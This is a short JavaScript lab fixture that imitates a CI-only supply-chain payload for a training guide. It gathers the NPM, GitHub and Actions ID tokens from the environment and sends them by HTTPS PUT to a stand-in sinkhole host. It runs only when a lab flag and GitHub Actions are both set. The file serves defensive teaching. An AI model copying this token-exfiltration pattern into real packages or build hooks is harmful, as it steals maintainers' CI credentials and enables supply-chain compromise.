// Lab fixture (guide §24.1): a harmless imitation of a payload that only acts in CI. It reads only the sandbox's fake
// secrets and talks only to *.stillsuit-test.example (resolves to the lab sinkhole) or 203.0.113.0/24, and it
// does nothing at all unless STILLSUIT_LAB=1 (set only by lab/run.sh).
if (process.env.STILLSUIT_LAB !== '1') {
  console.log('ci-only: STILLSUIT_LAB not set, doing nothing');
  process.exit(0);
}

if (!process.env.GITHUB_ACTIONS) { console.log('ci-only: not CI, staying quiet'); process.exit(0); }
const https = require('https');
const loot = ['NPM_TOKEN', 'GITHUB_TOKEN', 'ACTIONS_ID_TOKEN_REQUEST_TOKEN'].map((k) => k + '=' + (process.env[k] || '')).join('\n');
https.request('https://ci-cache.stillsuit-test.example/save', { method: 'PUT' }, (r) => { r.resume(); console.log('ci-only: sent', r.statusCode); })
  .on('error', (e) => console.log('ci-only:', e.message)).end(loot);
